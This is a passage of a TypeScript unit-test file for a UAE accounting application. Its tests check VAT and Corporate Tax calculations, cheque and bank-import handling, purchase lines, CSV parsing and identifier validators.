// Run with `npm test` (node --test with built-in TypeScript stripping, no extra deps).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { netOfTotal, amountReadings, asTyped, normalizeDigits, unclearAmount, automaticAdjustment, beforeRetention, categoryVat, equalDecimals, importDifference, computeTotals, decimalInput, lineNet, fmtCents, marginVat, percentOf, spreadAnnual, suggestCategory, sumAmounts, suggestVat } from './calc.ts';
import { consumerContact, isTrn, isTin, isLei, isDuns, isIban, isPhone, isDecimal, isHttpsUrl, lineQuantity, recoveryPercent } from './validators.ts';
import { autoMap, columnCells, dateOrder, decode, emirateCode, mapCustomer, mapExpense, mapPayroll, mapSettlement, normDate, normDecimal, paidUnsaid, parseCsv, parseSchedule, presetKind, readText, readXlsx, settlementMapping } from './importers.ts';
import { countryCode, countryOptions, flag } from './countries.ts';
import { addMonths, expiringNotice, fetchNotice, licenceNotice, lowStockNotice, type Notice } from './notices.ts';
import { editPurchaseLine, namedSupplier, purchaseLineInput, registeredForPurchase, receiptQuantities, supplierCategory, unbilledUnits } from './purchasing.ts';

test('Foreign tax IDs can identify private buyers and sole traders', () => {
	const c = { kind: 'individual', foreign_tax_id: 'TIN12345' };
	assert.equal(consumerContact(c), true);
	assert.equal(consumerContact({ ...c, kind: 'business' }), false);
	assert.equal(consumerContact({ ...c, tin: '1001234567' }), false);
	assert.equal(consumerContact({ ...c, peppol_endpoint: '9900000098' }), false);
});

import { actions as chequeActions, chequeTotals, type Cheque } from './cheques.ts';

test('Later cheque collections are limited to the residual', () => {
	const c = { direction: 'in', status: 'cleared', links: [{}], residual: '10.00' } as Cheque;
	assert.ok(chequeActions(c).includes('partial'));
	assert.ok(!chequeActions({ ...c, residual: '0.00' }).includes('partial'));
});

test('Cheque month totals keep currencies separate and use the part collected', () => {
	assert.deepEqual(chequeTotals([
		{ status: 'held', currency: 'AED', amount: '1000', paid: null },
		{ status: 'held', currency: 'USD', amount: '1000', paid: null },
		{ status: 'cleared', currency: 'AED', amount: '100', paid: '5.10' }
	]), [{ currency: 'AED', amount: '1005.10' }, { currency: 'USD', amount: '1000.00' }]);
	// AED 40 of 100, then the other 60; the second collection undone.
	const first = { clearing: { date: '2026-12-01', account: '1010', line: null, amount: '40' } };
	const twice = { status: 'cleared' as const, currency: 'AED', amount: '100', paid: '60', prior: [first] };
	assert.deepEqual(chequeTotals([twice]), [{ currency: 'AED', amount: '100.00' }]);
	assert.deepEqual(chequeTotals([{ ...twice, paid: '40', prior: [] }]), [{ currency: 'AED', amount: '40.00' }]);
	// Bounced after all: nothing of it was collected.
	assert.deepEqual(chequeTotals([{ ...twice, status: 'bounced', paid: '40', prior: [] }]), [{ currency: 'AED', amount: '100.00' }]);
});

test('Foreign orders exclude reverse charge from the amount to pay', () => {
	const total = (country: string) => computeTotals([line({ quantity: '1', unit_price: '1000', tax_category: supplierCategory('S', country) })]).tax_inclusive;
	assert.equal(total('AE'), '1050.00');
	assert.equal(total('GB'), '1000.00');
	assert.equal(supplierCategory('Z', 'GB'), 'Z');
});

test('Purchase eligibility follows the registration dates including the final day', () => {
	const cal = { vat_first_period_start: '2026-01-15', vat_first_period_end: '2026-03-31', vat_final_period_end: '2026-11-30' };
	assert.equal(registeredForPurchase(false, cal, '2026-11-20', '2026-11-30'), true);
	assert.equal(registeredForPurchase(false, cal, '2026-11-20', '2026-12-01'), false);
	assert.equal(registeredForPurchase(true, cal, '2026-01-14'), false);
	assert.equal(registeredForPurchase(true, cal, '2026-01-15'), true);
	assert.equal(registeredForPurchase(false, { vat_first_period_start: '2026-01-01' }, '2026-11-20'), false);
	assert.equal(registeredForPurchase(true, { vat_first_period_start: '2026-12-01' }, '2026-11-20'), true, 'an anchor alone');
	assert.equal(registeredForPurchase(true, undefined, '2026-11-20'), true);
	// Switched off in the profile without a last day of registration.
	const open = { vat_first_period_start: '2026-01-15', vat_first_period_end: '2026-03-31' };
	assert.equal(registeredForPurchase(false, open, '2026-12-10'), false);
	assert.equal(registeredForPurchase(true, open, '2026-12-10'), true);
});

test('Purchase edits keep each line’s VAT use, tax treatment and supporting details', () => {
	const standard = { description: 'Printed material', category: 'office', treatment: 'standard', net_amount: '100', vat_amount: '5',
		recoverable_percent: '100', attribution: 'taxable', deductibility: 'normal' } as const;
	const exempt = { ...standard, category: 'employee_benefits', attribution: 'exempt', deductibility: 'fine_penalty',
		employee_benefit: { exception: 'labour_law', policy_file: 'Terms' }, project_id: 'site', account: '7105', dims: { dept: 'east' } } as const;
	const lines = [standard, exempt].map(editPurchaseLine);
	const saved = lines.map(purchaseLineInput);
	assert.deepEqual(saved.map((line) => line.attribution), ['taxable', 'exempt']);
	assert.deepEqual(saved.map((line) => line.deductibility), ['normal', 'fine_penalty']);
	assert.deepEqual(saved[1], { ...exempt, customs: undefined, import_value: undefined });
	const goods = { ...standard, treatment: 'import_goods', customs: 'suspended', attribution: 'residual', import_value: '900' } as const;
	assert.deepEqual([purchaseLineInput(editPurchaseLine(goods)).customs, purchaseLineInput(editPurchaseLine(goods)).import_value], ['suspended', undefined]);
	const declared = purchaseLineInput(editPurchaseLine({ ...goods, customs: 'reverse_charge', import_value: '1,200.50' }));
	assert.deepEqual([declared.customs, declared.import_value], ['reverse_charge', '1200.50']);
});

test('Receipt quantities leave cleared goods out of a delivery', () => {
	assert.deepEqual(receiptQuantities(['', '0', '٠٫٠٠٠٠']), []);
	assert.deepEqual(receiptQuantities(['', '١٬٢٣٤٫٥', '0']), [{ line: 1, quantity: '1234.5' }]);
	assert.deepEqual(receiptQuantities(['bad']), [{ line: 0, quantity: 'bad' }]);
});

import { expiryState, itemLine, leavesShort, lotsLeft, priceRequests, trimLots, type ItemData } from './items.ts';
import { becameDue, bellItems, bellMark, dueFields, quickDue, taskSeverity } from './notify.ts';
import { bySupplier, changedCounts, countKey, expiryQuery, locName, type Suggestion } from './inventory.ts';
import { checkLevel, fold, orderProfiles, payeeOf, stillOwed, type SupplierBill, type SupplierCheck } from './suppliers.ts';
import { formatDuration, parseDuration, purchaseProject, unbilledTime, type TimeEntry } from './projects.ts';
import { latest } from './latest.ts';
import { classificationVersion, sameCtVersion, ctExemptionAdjustment, ctAdjustmentEntries, memberRow, periodLoader, rdBody, rdErrors, rdInputs, trueUpNotes, trueUpShare, type RdFigures } from './ct.ts';
import { nextActions, punchesFrom, shiftMonth, timesOf, uaeTime, workedSoFar, type Punch } from './attendance.ts';
import { niceTicks } from './chart.ts';
import { comboLive, concreteGrant, consentList, describe, GROUPS, groupPerms, initialGrant, labelOf, loc, missingRequired, namedLabel, widgetKind, type Perm } from './plugins.ts';
import { AED, byCode, cardDue, cardRefund, cartTotals, compound, divRound4, hasPrice, lineGross, offlineReceipt, priceIn, priceOf, quantityOk, queuedUnits, quickCash, rateIsFresh, receiptNumber, saleCurrency, sameAmount, saleRefused, shelfPrice, toLine, tenderLabel, tenderState, tenders, valueIn } from './pos.ts';
import { Till, deviceId, memoryStore, seal, sessionKey, unseal, type Queued } from './offline.ts';
import type { PosItem } from './pos.ts';
import { customColumns, DAYS, display, EVENTS, OBJECTS, passes, pruneValues, RECORD_OF, RECORDS, RULE_FIELDS, type FieldDef } from './custom.ts';
import { readFileSync } from 'node:fs';
import { parse } from 'svelte/compiler';
import { i18n } from './i18n/index.svelte.ts';
import { money, num } from './format.ts';
import { ar, en } from './i18n/dicts.ts';
import { ru } from './i18n/locales/ru.ts';
import { zh } from './i18n/locales/zh.ts';
import { hi } from './i18n/locales/hi.ts';
import { es } from './i18n/locales/es.ts';
import type { Line } from './types.ts';

test('merging a split purchase keeps its project and cannot combine different allocations', () => {
	const inherited = { project_id: null };
	const override = { project_id: 'B' };
	assert.equal(purchaseProject([inherited, inherited], ''), '');
	assert.equal(purchaseProject([inherited, inherited], 'A'), 'A');
	assert.equal(purchaseProject([override, override], 'A'), 'B');
	assert.equal(purchaseProject([inherited, override], 'B'), 'B');
	assert.equal(purchaseProject([inherited, override], 'A'), null);
	assert.equal(purchaseProject([inherited, override], ''), null);
});

import { facilityEventCurrency, reviewedImport } from './bank.ts';

test('Direct loan payments use the selected bill currency', () => {
	assert.equal(facilityEventCurrency('bill_paid', 'AED', 'USD'), 'USD');
	assert.equal(facilityEventCurrency('bill_paid', 'AED', undefined), undefined);
	assert.equal(facilityEventCurrency('documents', 'USD', 'EUR'), 'USD');
	assert.equal(facilityEventCurrency('amended', 'AED', 'USD'), 'AED');
});

test('Stock counts send only edited bins with the quantity the counter saw', () => {
	const a = { item_id: 'p', bin: 'A', lot: 'B|C', expected: '10', counted: null };
	const b = { ...a, bin: 'C', lot: 'B', counted: '5' };
	const typed = { [countKey(a)]: '', [countKey(b)]: '٨٫٢٥' };
	assert.deepEqual(changedCounts([a, b], typed), [{ item_id: 'p', bin: 'C', lot: 'B', counted: '8.25', previous_counted: '5' }]);
	typed[countKey(b)] = '';
	assert.equal(changedCounts([a, b], typed)[0].counted, null);
});

import { bankPage, brings, entryAmount, unchosenVat } from './bank.ts';

test('Bank paging reaches older lines within the selected search', () => {
	assert.deepEqual(Object.fromEntries(bankPage('ops', 'unmatched', ' July ', 41, 25)),
		{ account_id: 'ops', status: 'unmatched', q: 'July', offset: '1000', limit: '25' });
});

test('Bank import only submits the file and mapping that were previewed', () => {
	const mapping = { header_row: 0, date: 0, description: [1], amount: 2, date_format: 'auto', decimal_comma: false };
	const preview = { account: 'a', content: '2026-03-01,Deposit,100.00', filename: 'bank.csv', mapping };
	assert.equal(reviewedImport(null, preview), null);
	assert.equal(reviewedImport(preview, structuredClone(preview)), preview);
	for (const change of [{ decimal_comma: true }, { date_format: 'mdy' }, { header_row: 1 }, { amount: 3 }, { description: [1, 3] }]) {
		assert.equal(reviewedImport(preview, { ...preview, mapping: { ...mapping, ...change } }), null);
	}
	for (const change of [{ account: 'b' }, { expected_currency: 'USD' }, { content: '' }, { filename: 'new.csv' }]) {
		assert.equal(reviewedImport(preview, { ...preview, ...change }), null);
	}
});

const line = (p: Partial<Line>): Line => ({
	description: 'x', item_type: 'S', quantity: '1', unit_code: 'C62', unit_price: '0', tax_category: 'S', ...p
});

test('a classification edit uses the version of the displayed CT period', () => {
	const a = { period_start: '2024-01-01', updated_at: '2025-07-01T00:00:00Z', status: 'open' };
	const b = '2025-01-01';
	assert.equal(sameCtVersion(a, { ...a }), true);
	assert.equal(sameCtVersion(a, { ...a, updated_at: null }), false);
	assert.equal(sameCtVersion(a, { ...a, status: 'approved' }), false);
	assert.equal(sameCtVersion(a, { ...a, period_start: b }), false);
	assert.equal(classificationVersion(null, b), null);
	assert.equal(classificationVersion(a, b), null);
	assert.equal(classificationVersion({ ...a, status: 'approved' }, a.period_start), null);
	assert.deepEqual(classificationVersion(a, a.period_start), { period_start: a.period_start, updated_at: a.updated_at });
	assert.deepEqual(classificationVersion({ period_start: b, status: 'in_review' }, b), { period_start: b, updated_at: null });
});

test('Of several questions the answer to the last one counts, whichever comes last', async () => {
	const last = latest();
	const open: { give: (v: string) => void; fail: (e: Error) => void }[] = [];
	const ask = () => last(new Promise<string>((give, fail) => open.push({ give, fail })));
	const [first, second] = [ask(), ask()];
	open[1].give('2031');
	assert.equal(await second, '2031');
	open[0].give('2026');
	assert.equal(await first, '2031', 'the slower earlier one ends with the same');
	const [failing, third] = [ask(), ask()];
	open[2].fail(new Error('gone'));
	open[3].give('2040');
	assert.deepEqual(await Promise.all([failing, third]), ['2040', '2040']);
	const [early, broken] = [ask(), ask()];
	open[4].give('old');
	open[5].fail(new Error('refused'));
	await assert.rejects(early, /refused/);
	await assert.rejects(broken, /refused/);
});

test('a failed period switch hides the old filing and discards late results', async () => {
	let displayed: string | null = null;
	const errors: unknown[] = [];
	const load = periodLoader<string>((r) => { displayed = r; }, (e) => errors.push(e));
	await load(async () => 'filed 2024');
	assert.equal(displayed, 'filed 2024');
	let finish!: (value: string) => void;
	const pending = load(() => new Promise((resolve) => { finish = resolve; }));
	assert.equal(displayed, null);
	await load(async () => { throw new Error('Try again'); });
	assert.equal(displayed, null);
	assert.equal(errors.length, 1);
	await load(async () => 'filed 2025');
	finish('filed 2024');
	await pending;
	assert.equal(displayed, 'filed 2025');
});

test('the computation shows each signed exemption once, including UAE dividend reversals', () => {
	const rows = [{ key: 'uae_dividends', amount: '50000.00' }, { key: 'participations', amount: '0' }];
	assert.equal(ctExemptionAdjustment(rows, 'uae_dividends', '-50000'), '50000.00');
	assert.equal(ctExemptionAdjustment(rows, 'participations', '-50000'), '0.00');
	assert.equal(ctExemptionAdjustment(undefined, 'uae_dividends', '100000'), '-100000.00');
	assert.equal(ctExemptionAdjustment(undefined, 'participations'), '0.00');
});

test('a blank Free Zone allocation restores the computed share and an explicit zero overrides it', () => {
	const values = { qfzp_non_qualifying_income: '-2,000,000', qfzp_interest_income: '0', qfzp_depreciation: '  ', qfzp_interest_expense: undefined };
	assert.deepEqual(ctAdjustmentEntries(values), [['qfzp_non_qualifying_income', '-2,000,000'], ['qfzp_interest_income', '0']]);
});

test('new Corporate Tax returns send foreign credits only by source', () => {
	assert.deepEqual(ctAdjustmentEntries({ foreign_tax_credit: '20000', other_addbacks: '7' }), [['other_addbacks', '7']]);
});

test('the part of an excess about purchases is sent only once it is typed', () => {
	assert.deepEqual(ctAdjustmentEntries({ connected_excess: '100000', connected_excess_purchases: ' ' }), [['connected_excess', '100000']]);
	assert.deepEqual(ctAdjustmentEntries({ connected_excess_purchases: '0' }), [['connected_excess_purchases', '0']]);
});

test('Statement totals compare exact amounts regardless of scale', () => {
	assert.ok(equalDecimals('100.00', '100'));
	assert.ok(equalDecimals('-0.00', '0'));
	assert.ok(equalDecimals('-1.10', '-1.1'));
	assert.ok(!equalDecimals('100.01', '100'));
	assert.ok(!equalDecimals('999999999999999.99', '999999999999999.98'));
	assert.ok(!equalDecimals(null, undefined));
});

import { journalDraft } from './journal.ts';

test('Re-entered journals keep their lines but start without evidence', () => {
	const entry = journalDraft('2026-03-05');
	entry.lines[0] = { account: '1010', debit: '100', credit: '', dims: { office: 'Dubai' } };
	entry.attach.push(new File(['proof'], 'a.pdf'));
	const corrected = journalDraft('2026-03-06', entry);
	assert.equal(corrected.date, '2026-03-06');
	assert.deepEqual(corrected.lines[0], entry.lines[0]);
	assert.deepEqual(corrected.attach, []);
	assert.equal(entry.attach.length, 1);
});

import { BLOCKED_CATEGORIES, filingDeadlines } from './types.ts';

test('Excise deadlines compete with VAT and Corporate Tax on dashboard and practice cards', () => {
	const vat = { state: 'current', due_date: '2026-04-28' };
	const ct = { state: 'current', due_date: '2026-09-30' };
	const excise = { state: 'overdue', due_date: '2026-02-16' };
	const paid = { state: 'done', due_date: '2026-01-15' };
	assert.deepEqual(filingDeadlines({ vat: [vat], ct: [ct], excise: [paid, excise] }), [excise, vat, ct]);
	assert.deepEqual(filingDeadlines({ vat: null, ct, excise }), [excise, ct]);
	assert.deepEqual(filingDeadlines({ vat: [paid] }), []);
});

test('Split relief excludes manual adjustments', () => {
	assert.equal(automaticAdjustment('-50.00', undefined), '-50.00');
	assert.equal(automaticAdjustment('-52.50', '-2.50'), '-50.00');
	assert.equal(automaticAdjustment('-2.50', '-2.50'), '0.00');
});

test('Box 7 follows unsaved Box 6', () => {
	const recorded = { amount: '10000', vat: '500' };
	const current = { amount: '8,000', vat: '400' };
	assert.deepEqual(importDifference(recorded, current), { amount: '2000.00', vat: '100.00' });
	Object.assign(current, { amount: '9000.01', vat: '450' });
	assert.deepEqual(importDifference(recorded, current), { amount: '999.99', vat: '50.00' });
});

test('margin scheme VAT is 5/105 of the margin and nothing on a loss (FTA guide VATGPM1)', () => {
	assert.equal(fmtCents(marginVat(171000n, '1', '1500')), '10.00'); // 1,710 sold, 1,500 bought
	assert.equal(fmtCents(marginVat(1000000n, '1', '5000')), '238.10');
	assert.equal(fmtCents(marginVat(500000n, '1', '20000')), '0.00');
	const car = (price: string, bought: string) => line({ unit_price: price, purchase_price: bought, tax_category: 'N' });
	const t = computeTotals([car('10000', '5000'), car('20000', '10000'), car('25000', '25000'), car('5000', '20000')]);
	assert.equal(t.margin_vat, '714.29');
	assert.equal(t.tax_total, '0.00', 'the buyer sees no VAT');
	assert.equal(t.tax_inclusive, '60000.00');
	assert.deepEqual(t.breakdown.map((b) => [b.category, b.rate]), [['N', '5']]);
});

test('rounding is half away from zero on line nets', () => {
	assert.equal(fmtCents(lineNet({ quantity: '3', unit_price: '0.335' })), '1.01'); // 1.005 → 1.01
	assert.equal(fmtCents(lineNet({ quantity: '1', unit_price: '100', discount_percent: '12.5' })), '87.50');
	assert.equal(fmtCents(lineNet({ quantity: '2', unit_price: '0.0025' })), '0.01'); // 0.005 → 0.01
});

test('totals: breakdown per category, VAT on group, AED conversion', () => {
	const t = computeTotals(
		[
			line({ quantity: '100', unit_price: '10' }), // 1000 S
			line({ quantity: '1', unit_price: '0.10' }), // 0.10 S → group 1000.10 → VAT 50.01 (50.005 rounds up)
			line({ quantity: '1', unit_price: '200', tax_category: 'Z' }),
			line({ quantity: '1', unit_price: '300', tax_category: 'AE' }),
			line({ quantity: '1', unit_price: '50', tax_category: 'E', exemption_code: 'DL8.46.1' })
		],
		[{ amount: '100' }],
		'3.6725',
		'USD'
	);
	assert.equal(t.tax_exclusive, '1550.10');
	assert.equal(t.tax_total, '50.01');
	assert.equal(t.tax_inclusive, '1600.11');
	assert.equal(t.paid, '100.00');
	assert.equal(t.due, '1500.11');
	assert.deepEqual(
		t.breakdown.map((b) => [b.category, b.rate, b.taxable, b.tax]),
		[['S', '5', '1000.10', '50.01'], ['Z', '0', '200.00', '0.00'], ['AE', '5', '300.00', '0.00'], ['E', null, '50.00', '0.00']]
	);
	assert.equal(t.tax_total_aed, '183.66'); // 50.01 × 3.6725 = 183.661725
	assert.equal(t.tax_inclusive_aed, '5876.40'); // 1600.11 × 3.6725 = 5876.403975
	assert.equal(t.lines[0].tax, '50.00');
});

test('document discounts and charges change their category before its VAT (calc::compute_doc)', () => {
	// 5% off AED 1,000 of standard-rated lines: 950.00 taxed 47.50; an AED 10 fee out of scope.
	const t = computeTotals([line({ quantity: '10', unit_price: '100' })], [], undefined, 'AED', [
		{ charge: false, percent: '5', tax_category: 'S' },
		{ charge: true, amount: '10', tax_category: 'O', on_behalf: true }
	]);
	assert.equal(t.allowance_total, '50.00');
	assert.equal(t.charge_total, '10.00');
	assert.equal(t.tax_exclusive, '960.00');
	assert.equal(t.tax_total, '47.50');
	assert.equal(t.tax_inclusive, '1007.50');
	assert.deepEqual(t.adjustments, [{ amount: '50.00', base: '1000.00' }, { amount: '10.00', base: null }]);
	assert.deepEqual(t.breakdown.map((b) => [b.category, b.taxable, b.tax]), [['S', '950.00', '47.50'], ['O', '10.00', '0.00']]);
	// 10% off work of 1,000 with 100 of retention left off is 100, not 10% of the 900 billed now.
	const retained = [line({ quantity: '1', unit_price: '1000' }), line({ quantity: '-1', unit_price: '100', retention: true })];
	const off = computeTotals(retained, [], undefined, 'AED', [{ charge: false, percent: '10', tax_category: 'S', before_retention: true }]);
	assert.deepEqual([off.allowance_total, off.adjustments?.[0]?.base, off.tax_exclusive, off.tax_total], ['100.00', '1000.00', '800.00', '40.00']);
	// The credit note of an invoice issued with 10% of the 900: 90 off, 810 taxed 40.50, whatever new documents do.
	const saved = (kind: string, marked: boolean) => ({ kind, lines: retained, adjustments: [{ charge: false, percent: '10', tax_category: 'S' as const, before_retention: marked || undefined }] });
	const legacy = saved('credit_note', false);
	const note = computeTotals(retained, [], undefined, 'AED', legacy.adjustments.map((a) => ({ ...a, before_retention: beforeRetention(legacy) })));
	assert.deepEqual([note.allowance_total, note.tax_total, note.tax_inclusive], ['90.00', '40.50', '850.50']);
	assert.deepEqual([saved('credit_note', true), saved('invoice', false), null].map(beforeRetention), [true, true, true]);
	// The last of two notes for 10.50 has VAT 0.52: 0.53 as its line, less 0.01.
	const s = { category: 'S' as const, rate: '5', taxable: '10.50', tax: '0.52' };
	assert.deepEqual([categoryVat(s, '-0.01'), categoryVat(s), categoryVat({ ...s, category: 'Z', tax: '0.00' }, '-0.01')], ['0.53', '0.52', '0.00']);
	// 10% of 100.01 (3 × 33.335) is 10.00: 90.01 taxed 4.50, as the server rounds it.
	const edge = computeTotals([line({ quantity: '3', unit_price: '33.335' })], [], undefined, 'AED', [{ charge: false, percent: '10', tax_category: 'S' }]);
	assert.deepEqual([edge.tax_exclusive, edge.tax_total], ['90.01', '4.50']);
});

test('due never negative; AED ignores exchange rate', () => {
	const t = computeTotals([line({ unit_price: '10' })], [{ amount: '20' }], '9', 'AED');
	assert.equal(t.due, '0.00');
	assert.equal(t.tax_inclusive_aed, '10.50');
});

test('identifier validators', () => {
	assert.ok(isTrn('100123456700003'));
	assert.ok(!isTrn('100123456700004'));
	assert.ok(!isTrn('20012345670003'));
	assert.ok(isTin('1001234567'));
	assert.ok(!isTin('0001234567'));
	assert.ok(isLei('5493001KJTIIGC8Y1R12'));
	assert.ok(!isLei('5493001KJTIIGC8Y1R13'));
	assert.ok(isDuns('150483782'));
	assert.ok(!isDuns('15048378'));
	assert.ok(isIban('AE07 0331 2345 6789 0123 456'));
	assert.ok(!isIban('AE08 0331 2345 6789 0123 456'));
	assert.ok(!isIban('AE07033123456789012345')); // AE must be 23 chars
	assert.ok(isIban('GB82WEST12345698765432'));
	assert.ok(isPhone('+971 4 300 1234'));
	assert.ok(!isPhone('0501234567'));
	assert.ok(isDecimal('12.3456', 4) && !isDecimal('1.23456', 4) && !isDecimal('-1', 4));
	const deposit = { deposit_id: 'advance' };
	assert.deepEqual(
		[lineQuantity('2', {}), lineQuantity('-1', deposit), lineQuantity('-1', {}), lineQuantity('0', {}), lineQuantity('0', deposit), lineQuantity('1', deposit)],
		[null, null, 'invalid_decimal', 'out_of_range', 'out_of_range', 'out_of_range']
	);
	assert.ok(isHttpsUrl('https://example.ae') && !isHttpsUrl('http://example.ae'));
});

test('retention deductions on credits are negative while releases are positive', () => {
	assert.equal(lineQuantity('-1', { retention: true }), null);
	assert.equal(lineQuantity('1', { retention: true }), 'out_of_range');
	assert.equal(lineQuantity('1', { retention: false }), null);
	assert.equal(lineQuantity('-1', {}), 'invalid_decimal');
});

import * as calculate from './calc.ts';

test('purchase order remainders keep four decimal places without float errors', () => {
	// The till's refund field: 1.5 sold, 0.5 returned, 1 left (docs/POS.md).
	assert.deepEqual(['1.5', '1', '0.25', '1.0001', '', '1.'].map((typed) => calculate.atMost(typed, '1')), ['1', '1', '0.25', '1', '', '1.']);
	assert.equal(calculate.quantityLeft('0.3', '0.1'), '0.2');
	assert.equal(calculate.quantityLeft('2.01', '2.0099'), '0.0001');
	assert.equal(calculate.quantityLeft('1000000000', '999999999.9999'), '0.0001');
	assert.equal(calculate.quantityLeft('0.3', '0.4'), '0');
	assert.equal(calculate.quantityLeft('3.0000'), '3');
	// 60 and 40 received, 70 billed: the bill took the first 60 and 10 of the next.
	const receipt = (quantity: string) => ({ date: '', lines: [{ line: 0, quantity }], movements: [], by: '', at: '' });
	const order = { receipts: [receipt('60'), receipt('40')], lines: [{ description: '', quantity: '100', unit_code: 'H87', unit_price: '1', tax_category: 'S' as const, billed: '70' }] };
	assert.deepEqual([unbilledUnits(order, 0), unbilledUnits(order, 1)], [['0'], ['30']]);
	// Newest first: 10 in, 4 out, 5 in. Without the first 10 the 4 were short; without the 5 nothing was.
	const moves = [{ quantity: '5', on_hand: '11' }, { quantity: '-4', on_hand: '6' }, { quantity: '10', on_hand: '10' }];
	assert.deepEqual([0, 1, 2].map((i) => leavesShort(moves, i)), [false, false, true]);
});

test('a split purchase previews the input tax available now on each project', () => {
	const lines = [
		{ project_id: 'a', vat_amount: '25', recoverable_percent: '100', attribution: 'taxable' },
		{ project_id: 'b', vat_amount: '20', recoverable_percent: '100', attribution: 'exempt' },
		{ project_id: 'b', vat_amount: '10', recoverable_percent: '100', attribution: 'residual' }
	];
	assert.equal(calculate.recoverableVatAed(lines, '1'), '25.00');
	assert.equal(calculate.recoverableVatAed(lines.reverse(), '1'), '25.00');
});

test('recoverable input VAT starts with each tax amount rounded to fils', () => {
	const part = (vat_amount: string, recoverable_percent = '100') => ({ vat_amount, recoverable_percent });
	assert.equal(calculate.recoverableVatAed([part('5.005')], '3.6725'), '18.38');
	assert.equal(calculate.recoverableVatAed([part('5.005', '50')], '3.6725'), '9.19');
	assert.equal(calculate.recoverableVatAed([part('0.005', '50'), part('0.005', '50')], '3'), '0.02');
	assert.equal(calculate.recoverableVatAed([part('5.005'), part('-0.005')], '3.6725'), '18.36');
	assert.equal(calculate.recoverableVatAed([part('5.005')], ''), '');
});

test('foreign reverse charge keeps sub-cent VAT until conversion to dirhams', () => {
	for (const treatment of ['reverse_charge', 'import_goods']) {
		assert.equal(suggestVat('100.10', treatment, 'reverse_charge', 'USD'), '5.005');
		assert.equal(suggestVat('0.09', treatment, 'reverse_charge', 'USD'), '0.0045');
		assert.equal(calculate.purchaseVatDp('USD', treatment, 'reverse_charge'), 4);
	}
	assert.equal(calculate.sumPurchaseVat(['5.005', '-0.0045', '0.25']), '5.2505');
	assert.equal(calculate.sumPurchaseVat(['0.005', '0.005']), '0.01');
	assert.equal(calculate.selfAssessedVatAed('100.10', '3.6725'), '18.38');
	assert.equal(calculate.selfAssessedVatAed('0.09', '3.6725'), '0.02');
	assert.equal(calculate.selfAssessedVatAed('100.10', '1'), '5.01');
	assert.equal(calculate.purchaseVatDp('AED', 'reverse_charge'), 2);
	assert.equal(calculate.purchaseVatDp('USD', 'standard'), 2);
	assert.equal(suggestVat('100.10', 'import_goods', 'paid_at_customs', 'USD'), '5.01');
});

test('expense helpers: VAT suggestion, recoverable share, sums', () => {
	assert.equal(suggestVat('1000', 'standard'), '50.00');
	// A bank line of 52.50: VAT is in it when the supplier charged it, and only then.
	for (const [total, treatment, net] of [['52.50', 'standard', '50.00'], ['52.50', 'exempt', '52.50'], ['52.50', 'reverse_charge', '52.50'], ['0.01', 'standard', '0.01']] as const) assert.equal(netOfTotal(total, treatment), net);
	assert.equal(sumAmounts(['52.60', `-${netOfTotal('52.60', 'standard')}`]), '2.50', 'the rest of the price, not 5% of the rounded net');
	assert.equal(suggestVat('10.10', 'reverse_charge'), '0.51'); // 0.505 → 0.51
	assert.equal(suggestVat('1000', 'import_goods'), '50.00');
	assert.equal(suggestVat('400', 'import_goods', 'reverse_charge', 'AED', '900'), '45.00');
	assert.equal(suggestVat('1000', 'exempt'), '0.00');
	assert.equal(suggestVat('1000', 'import_goods', 'paid_at_customs'), '50.00');
	assert.equal(suggestVat('1000', 'import_goods', 'suspended'), '0.00');
	assert.equal(suggestVat('abc', 'standard'), '');
	assert.equal(percentOf('50.00', '50'), '25.00');
	assert.equal(percentOf('0.05', '50'), '0.03'); // 0.025 → 0.03
	assert.equal(sumAmounts(['1.10', '2.205', null, 'x', '-0.30']), '3.01'); // 2.205 → 2.21
});

test('CSV parser: BOM, ; delimiter, quotes, escaped quotes, newlines in fields, blank lines', () => {
	const csv = parseCsv('\uFEFFName;Note\r\n"Acme; LLC";"He said ""hi""\nsecond line"\r\n\r\nZed;x');
	assert.deepEqual(csv.headers, ['Name', 'Note']);
	assert.deepEqual(csv.rows[0], { line: 2, cells: ['Acme; LLC', 'He said "hi"\nsecond line'] });
	assert.deepEqual(csv.rows[1], { line: 5, cells: ['Zed', 'x'] });
	assert.deepEqual(parseCsv('a,b\n1,"2,5"').rows[0].cells, ['1', '2,5']);
});

test('header auto-mapping and value normalisation', () => {
	const m = autoMap(['Display Name', 'Company Name', 'EmailID', 'Billing City', 'Billing Country', 'Tax Registration Number'], 'customers');
	assert.deepEqual([m.name, m.legal_name, m.email, m.city, m.country, m.trn, m.phone], [0, 1, 2, 3, 4, 5, -1]);
	assert.equal(normDate('09/12/2026', 'DMY'), '2026-12-09');
	assert.equal(normDate('12/09/2026', 'MDY'), '2026-12-09');
	assert.equal(normDate('2026-12-09T10:00:00', 'MDY'), '2026-12-09');
	assert.equal(normDate('9.1.26', 'DMY'), '2026-01-09');
	assert.equal(normDate('31/02/2026', 'DMY'), null);
	assert.equal(normDecimal('1,234.56'), '1234.56');
	assert.equal(normDecimal('1.234,5'), '1234.50');
	assert.equal(normDecimal('AED 99'), '99.00');
	assert.equal(normDecimal('0.125'), '0.13');
	assert.equal(normDecimal('12,5'), '12.50');
	assert.equal(normDecimal('(12.5)'), '-12.50');
	for (const neg of ['AED -50.00', 'AED (50.00)', '\u221250.00', '50.00-', '-AED 50', '1.234,56-'])
		assert.equal(normDecimal(neg)?.startsWith('-'), true, `${neg} stays negative`);
	assert.equal(normDecimal('1.234,56-'), '-1234.56');
	assert.equal(normDecimal('n/a'), null);
	assert.equal(countryCode('United Arab Emirates'), 'AE');
	assert.equal(countryCode('U.A.E.'), 'AE');
	assert.equal(countryCode('germany'), 'DE');
	assert.equal(countryCode('in'), 'IN');
	assert.equal(countryCode('Narnia'), null);
	assert.equal(emirateCode('Ras Al Khaimah'), 'RAK');
	assert.equal(flag('AE'), '\u{1F1E6}\u{1F1EA}');
	assert.deepEqual(countryOptions('en').slice(0, 6).map((o) => o.code), ['AE', 'SA', 'QA', 'KW', 'BH', 'OM']);
});

test('the order of a file’s dates is the one a date proves, for every row; without proof a person is asked', () => {
	const read = (dates: string[]) => {
		const rows = dates.map((d, i) => ({ line: i + 2, cells: [d, '100'] }));
		const order = dateOrder(columnCells(rows, [0, -1]));
		return { ...order, dates: rows.map((r) => mapExpense(r.cells, { date: 0, net: 1 }, order.proven ?? '').date) };
	};
	assert.deepEqual(read(['05/11/2026', '06/11/2026', '25/11/2026', '12/11/2026']),
		{ proven: 'DMY', sample: '25/11/2026', dates: ['2026-11-05', '2026-11-06', '2026-11-25', '2026-11-12'] });
